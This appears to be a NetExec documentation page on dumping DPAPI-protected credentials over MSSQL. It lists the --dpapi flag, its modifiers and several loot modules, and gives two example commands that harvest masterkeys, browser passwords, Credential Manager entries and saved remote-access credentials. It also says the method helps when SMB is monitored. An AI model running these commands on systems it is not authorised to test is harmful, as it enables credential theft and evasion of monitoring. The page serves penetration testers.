---
description: Dump DPAPI credentials using NetExec
---

# Dump DPAPI

You can dump DPAPI credentials over **MSSQL** with `--dpapi`. NetExec dumps LSA for SYSTEM DPAPI keys, collects user/SYSTEM masterkeys, then loots Credential Manager, Chromium/Firefox browsers, and vaults — useful when SMB is monitored or blocked.

The same `--dpapi` flag is also available on WinRM and WMI. Related DPAPI-backed loot modules that support MSSQL: `mobaxterm`, `mremoteng`, `rdcman`, `wam`, `wifi` (and `dpapi_hash`). The `vnc` module supports SMB/WMI/WinRM but **not** MSSQL.

Optional modifiers: `--dpapi cookies` and `--dpapi nosystem` (skip SYSTEM masterkeys).

***

#### Usage

### Core DPAPI dump

```bash
nxc mssql <ip> -u user -p 'PASSWORD' --dpapi
```

### DPAPI-backed loot modules (MSSQL-supported)

```bash
nxc mssql <ip> -u user -p 'PASSWORD' -M mobaxterm -M mremoteng -M rdcman -M wam -M wifi
```

#### References
